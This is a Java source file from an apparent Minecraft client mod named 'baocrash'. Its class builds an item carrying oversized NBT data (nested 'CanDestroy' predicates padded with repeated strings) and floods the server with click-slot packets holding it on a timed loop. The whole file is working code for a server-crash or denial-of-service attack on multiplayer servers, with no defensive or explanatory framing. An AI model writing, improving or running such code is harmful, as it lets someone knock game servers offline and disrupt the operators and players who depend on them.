package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger; // Added

public class Cipher3 {
    private static ScheduledExecutorService ex;
    public static void send(int packets, int length, int amount, int size, int sleep, long loops) {
        if (ex != null && !ex.isShutdown()) ex.shutdownNow();
        NbtCompound root = new NbtCompound(); NbtList predicates = new NbtList();
        for (int i = 0; i < amount; i++) {
            NbtCompound pred = new NbtCompound(); NbtList props = new NbtList();
            for (int j = 0; j < length; j++) {
                NbtCompound prop = new NbtCompound(); prop.putString("name", "minecraft:stone"); prop.putString("value", "A".repeat(Math.min(size, 100)));
                props.add(prop);
            }
            pred.put("Properties", props); predicates.add(pred);
        }
        root.put("CanDestroy", predicates);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        AtomicInteger check = new AtomicInteger(0);
        ex = Executors.newSingleThreadScheduledExecutor();
        ex.scheduleWithFixedDelay(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 37, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check.getAndIncrement();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}